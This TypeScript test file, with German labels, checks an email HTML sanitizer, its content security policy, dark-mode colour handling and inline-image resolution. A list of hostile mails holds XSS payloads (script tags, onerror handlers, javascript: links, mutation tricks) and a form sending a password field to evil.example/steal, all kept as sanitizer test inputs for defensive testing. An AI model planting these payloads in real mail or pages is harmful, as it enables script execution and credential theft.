import {
  contentSecurityPolicy,
  hasInlineImages,
  inlineImageMap,
  mailDocument,
  plainTextHtml,
  referencedIds,
  sanitizeMailHtml,
} from "./mail-html";

/** Bereinigt und liefert das Ergebnis als durchsuchbares Dokument. */
function clean(html: string, allowRemote = false) {
  const result = sanitizeMailHtml(html, allowRemote);
  const doc = new DOMParser().parseFromString(result.html, "text/html");
  return { ...result, doc };
}

/** Bösartige Mails: Nichts davon darf Skripte ausführen oder Daten senden. */
const HOSTILE: [string, string][] = [
  ["Skript-Element", "<p>Hallo</p><script>alert(1)</script>"],
  ["Ereignis-Attribut", '<img src="data:image/gif;base64,R0lGOD" onerror="alert(1)">'],
  ["javascript-Link", '<a href="javascript:alert(1)">klick</a>'],
  ["SVG mit Skript", '<svg><script>alert(1)</script><circle onload="alert(1)"/></svg>'],
  ["Formular", '<form action="https://evil.example/steal"><input name="pw"><button>OK</button></form>'],
  ["Meta-Weiterleitung", '<meta http-equiv="refresh" content="0;url=https://evil.example">'],
  ["Base-Element", '<base href="https://evil.example/">'],
  ["Eingebetteter Frame", '<iframe src="https://evil.example"></iframe>'],
  ["Object und Embed", '<object data="https://evil.example/x.swf"></object><embed src="x.swf">'],
  ["Stylesheet-Link", '<link rel="stylesheet" href="https://evil.example/s.css">'],
  ["Verschachteltes Markup", "<scr<script>ipt>alert(1)</scr</script>ipt>"],
  ["Kommentar-Trick", "<!--<img src=x onerror=alert(1)>-->"],
  ["noscript-Mutation", '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>'],
  ["Ping-Attribut", '<a href="https://example.org" ping="https://evil.example/track">x</a>'],
];

describe("sanitizeMailHtml", () => {
  it.each(HOSTILE)("entschärft: %s", (_, html) => {
    const { html: result, doc } = clean(html);

    expect(doc.querySelector("script, form, input, button, iframe, object, embed, meta, base, link")).toBeNull();
    expect(result).not.toMatch(/javascript:/i);
    expect(result).not.toMatch(/\son[a-z]+\s*=/i);
    expect(result).not.toMatch(/\sping=/i);
  });

  it("behält Text, Formatierung, Tabellen und Links", () => {
    const { doc } = clean(
      '<p style="color: red"><b>Wichtig</b></p><table><tr><td>Zelle</td></tr></table>' +
        '<a href="https://example.org/plan" target="_blank">Plan</a>',
    );

    expect(doc.querySelector("b")?.textContent).toBe("Wichtig");
    expect(doc.querySelector("p")?.getAttribute("style")).toBe("color: red");
    expect(doc.querySelector("td")?.textContent).toBe("Zelle");
    const link = doc.querySelector("a")!;
    expect(link.getAttribute("href")).toBe("https://example.org/plan");
    expect(link.hasAttribute("target")).toBe(false);
    expect(link.getAttribute("rel")).toBe("noopener noreferrer");
  });

  it("übernimmt Stilangaben aus dem Kopf der Mail", () => {
    const { doc } = clean(
      "<html><head><title>Newsletter</title><style>p { color: blue }</style></head>" +
        "<body><p>Text</p></body></html>",
    );

    expect(doc.querySelector("style")?.textContent).toContain("color: blue");
    expect(doc.body.textContent).not.toContain("Newsletter");
  });

  it("blockiert externe Bilder und Hintergründe und zählt sie", () => {
    const { doc, blockedRemote } = clean(
      '<img src="https://tracker.example/p.gif" width="1">' +
        '<img src="//cdn.example/logo.png">' +
        '<img srcset="small.png 1x, https://cdn.example/big.png 2x">' +
        '<table background="http://cdn.example/bg.png"><tr><td>x</td></tr></table>' +
        "<div style=\"background: url('https://cdn.example/bg.png')\">x</div>" +
        "<style>body { background-image: url(https://cdn.example/a.png) }</style>",
    );

    expect(blockedRemote).toBe(6);
    expect(doc.body.innerHTML).not.toMatch(/https?:\/\/|\/\/cdn/);
  });

  it("lässt eingebettete Bilder stehen", () => {
    const { doc, blockedRemote } = clean('<img src="data:image/png;base64,iVBORw0KGgo=">');

    expect(blockedRemote).toBe(0);
    expect(doc.querySelector("img")?.getAttribute("src")).toMatch(/^data:image\/png/);
  });

  it("lädt externe Bilder nach Freigabe", () => {
    const { doc, blockedRemote } = clean('<img src="https://cdn.example/logo.png">', true);

    expect(blockedRemote).toBe(0);
    expect(doc.querySelector("img")?.getAttribute("src")).toBe("https://cdn.example/logo.png");
  });

  it.each([
    ["leer", ""],
    ["nicht geschlossen", "<div><p>offen<table><tr><td>"],
    ["nur Text", "Einfach nur Text ohne Markup"],
    ["kaputte Attribute", '<p class="a" "b"=c>Text</p>'],
  ])("übersteht kaputtes HTML: %s", (_, html) => {
    expect(() => clean(html)).not.toThrow();
  });
});

describe("Mails mit eigenem dunklen Stil", () => {
  const OWN_DARK =
    "<html><head><style>p { color: #222222 }" +
    "@media (prefers-color-scheme: dark) { p { color: #ffffff } }" +
    "@media (max-width: 600px) { p { font-size: 18px } }</style></head><body><p>Beispieltext</p></body></html>";

  it("behält nur die helle Fassung, andere Bedingungen bleiben", () => {
    const css = clean(OWN_DARK).doc.querySelector("style")!.textContent;

    expect(css).not.toContain("prefers-color-scheme");
    expect(css).toContain("p { color: #222222 }");
    expect(css).toContain("@media (max-width: 600px) { p { font-size: 18px } }");
  });

  it("gilt auch für Attribute", () => {
    const { doc } = clean(
      '<style media="(prefers-color-scheme: dark)">p { color: #fff }</style>' +
        '<p style="color-scheme: dark; color: light-dark(#222, #fff)">x</p>',
    );

    expect(doc.querySelector("style")?.getAttribute("media")).toBe("(min-width: 1000000px)");
    expect(doc.querySelector("p")?.getAttribute("style")).toBe("--mail-color-scheme: dark; color: #222");
  });

  it("zählt externe Bilder der dunklen Fassung in light-dark() nicht", () => {
    const { blockedRemote } = clean(
      '<p style="background: light-dark(url(https://cdn.example/a.png), url(https://cdn.example/b.png))">x</p>',
    );

    expect(blockedRemote).toBe(1);
  });

  it("bleibt sicher, wenn beim Weglassen neues Markup entstünde", () => {
    const { html, doc } = clean("<style>p{}<light-dark(/style><img src=x onerror=alert(1)>, x)</style><p>Text</p>");

    expect(html).not.toMatch(/onerror/i);
    expect(doc.querySelector("img")).toBeNull();
  });
});

describe("plainTextHtml", () => {
  it("maskiert Markup und macht Webadressen klickbar", () => {
    const html = plainTextHtml(
      "Siehe <b>hier</b>: https://example.org/a?x=1&y=2.\r\nGruß",
    );
    const doc = new DOMParser().parseFromString(html, "text/html");

    expect(doc.querySelector("b")).toBeNull();
    expect(doc.querySelector("pre")?.textContent).toContain("<b>hier</b>");
    expect(doc.querySelector("a")?.getAttribute("href")).toBe("https://example.org/a?x=1&y=2");
  });
});

describe("mailDocument", () => {
  it("setzt eine Richtlinie ohne Skripte und ohne externe Bilder", () => {
    const { html } = mailDocument({ contentType: "html", content: "<p>Hallo</p>" }, false);
    const doc = new DOMParser().parseFromString(html, "text/html");
    const csp = doc
      .querySelector('meta[http-equiv="Content-Security-Policy"]')
      ?.getAttribute("content");

    expect(csp).toBe(contentSecurityPolicy(false));
    expect(csp).toContain("default-src 'none'");
    expect(csp).not.toContain("https:");
    expect(doc.body.querySelector("p")?.textContent).toBe("Hallo");
  });

  it("erlaubt nach Freigabe Bilder über https", () => {
    expect(contentSecurityPolicy(true)).toContain("img-src data: https:");
  });

  it("zeigt reinen Text maskiert an", () => {
    const { html } = mailDocument({ contentType: "text", content: "<script>x</script>" }, false);
    const doc = new DOMParser().parseFromString(html, "text/html");

    expect(doc.querySelector("script")).toBeNull();
    expect(doc.querySelector("pre.plain")?.textContent).toBe("<script>x</script>");
  });
});

describe("eigene Farben und Farben der App", () => {
  const LIGHT = { dark: false, bg: "#fffaf0", text: "#112233", accent: "#0a7b5c" };
  const DARK = { dark: true, bg: "#101418", text: "#eef2f5", accent: "#7fe0c0" };

  it.each([
    ["Textfarbe im style", '<p style="color: #333">Text</p>'],
    ["Hintergrund im style", '<table><tr><td style="background-color:#fff">x</td></tr></table>'],
    ["Kurzform background", '<div style="font-size: 12px; background: red">x</div>'],
    ["font color", '<font color="navy">Text</font>'],
    ["bgcolor", '<table bgcolor="#eeeeee"><tr><td>x</td></tr></table>'],
    ["Stylesheet", "<style>.box { color: blue }</style><p class=\"box\">x</p>"],
    ["Stylesheet im Kopf", "<html><head><style>body{background:#fafafa}</style></head><body>x</body></html>"],
    ["Attribute am body", '<html><body bgcolor="#000000" text="#ffffff"><p>x</p></body></html>'],
  ])("erkennt: %s", (_, html) => {
    expect(sanitizeMailHtml(html, false).ownColors).toBe(true);
  });

  it.each([
    ["schlichtes HTML", "<p><b>Hallo</b> <a href=\"https://example.org\">Link</a></p>"],
    ["nur Rahmenfarbe", '<p style="border-color: #ccc; border: 1px solid">x</p>'],
    ["Schrift und Abstände", '<p style="font-family: Arial; margin: 0">x</p>'],
  ])("ohne eigene Farben: %s", (_, html) => {
    expect(sanitizeMailHtml(html, false).ownColors).toBe(false);
  });

  it("nimmt die Farben der App nur auf Wunsch und nur ohne eigene Farben", () => {
    const plain = { contentType: "html", content: "<p>Hallo</p>" } as const;
    const colored = { contentType: "html", content: '<p style="color: red">Hallo</p>' } as const;
    const text = { contentType: "text", content: "Hallo" } as const;

    expect(mailDocument(plain, false)).toMatchObject({ dark: false, themed: false });
    expect(mailDocument(plain, false, LIGHT)).toMatchObject({ dark: false, themed: true });
    expect(mailDocument(colored, false, LIGHT)).toMatchObject({ dark: false, themed: false, toDarken: false });
    expect(mailDocument(plain, false, DARK)).toMatchObject({ dark: true, themed: true, toDarken: false });
    expect(mailDocument(text, false, DARK)).toMatchObject({ dark: true, themed: true, toDarken: false });
  });

  it.each([
    ["Schrift", '<p style="color: red">Hallo</p>'],
    ["nur Rahmen", '<p style="border: 1px solid #eee">Hallo</p>'],
    ["nur Rahmen im Stylesheet", "<style>td { border-top: 1px solid #eee }</style><p>Hallo</p>"],
  ])("liefert eigene Farben im dunklen Design hell, zum Umfärben: %s", (_, content) => {
    const { html, ...mail } = mailDocument({ contentType: "html", content }, false, DARK);

    expect(mail).toMatchObject({ dark: true, themed: true, toDarken: true });
    expect(html).toContain("color-scheme: light");
    expect(html).toContain("background: #ffffff");
    expect(html).toContain(`data-mail="${mail.id}"`);
  });

  it("nennt Grund, Schrift und Links mit ihren Werten, Variablen gelten im iframe nicht", () => {
    const { html } = mailDocument({ contentType: "text", content: "Hallo" }, false, LIGHT);

    expect(html).toContain("background: #fffaf0; color: #112233");
    expect(html).toContain("a { color: #0a7b5c; }");
    expect(html).not.toContain("var(--");
  });

  it("setzt das Farbschema im Dokument", () => {
    const body = { contentType: "text", content: "Hallo" } as const;

    expect(mailDocument(body, false).html).toContain("color-scheme: light");
    expect(mailDocument(body, false, DARK).html).toContain("color-scheme: dark");
  });
});

describe("eingebettete Bilder", () => {
  const PNG = "data:image/png;base64,iVBORw0KGgo=";
  const images = inlineImageMap([{ contentId: "Logo@example.org", url: PNG }]);
  const embed = (html: string) =>
    new DOMParser().parseFromString(sanitizeMailHtml(html, false, images).html, "text/html");

  it("ersetzt Verweise unabhängig von Schreibweise und Kodierung", () => {
    const doc = embed(
      '<img src="cid:logo@example.org"><img src="CID:Logo%40example.org">' +
        '<table background="cid:logo@example.org"><tr><td style="background: url(cid:logo@example.org)">x</td></tr></table>',
    );

    expect([...doc.images].map((i) => i.getAttribute("src"))).toEqual([PNG, PNG]);
    expect(doc.querySelector("table")?.getAttribute("background")).toBe(PNG);
    expect(doc.querySelector("td")?.getAttribute("style")).toContain(PNG);
  });

  it("zählt sie nicht als externe Inhalte und lässt Unbekanntes aus", () => {
    const { blockedRemote } = sanitizeMailHtml('<img src="cid:logo@example.org">', false, images);
    expect(blockedRemote).toBe(0);
    expect(embed('<img src="cid:fremd@example.org">').images[0].getAttribute("src")).not.toBe(PNG);
  });

  it("nennt die Bilder, auf die der Text verweist, in jeder Schreibweise", () => {
    const html =
      `<img src="cid:Logo@x"><td background='CID:a%40b'><p style="background: url(cid:c&amp;d)">` +
      "<img src=&quot;cid:e&#64;f&quot;></p>";
    expect([...referencedIds(html)]).toEqual(["logo@x", "a@b", "c&d", "e@f"]);
    expect(referencedIds("<p>Ohne Bild</p>").size).toBe(0);
  });

  it("erkennt Verweise nur in HTML", () => {
    expect(hasInlineImages({ contentType: "html", content: '<img src="cid:a">' })).toBe(true);
    expect(hasInlineImages({ contentType: "text", content: "cid:a" })).toBe(false);
  });
});
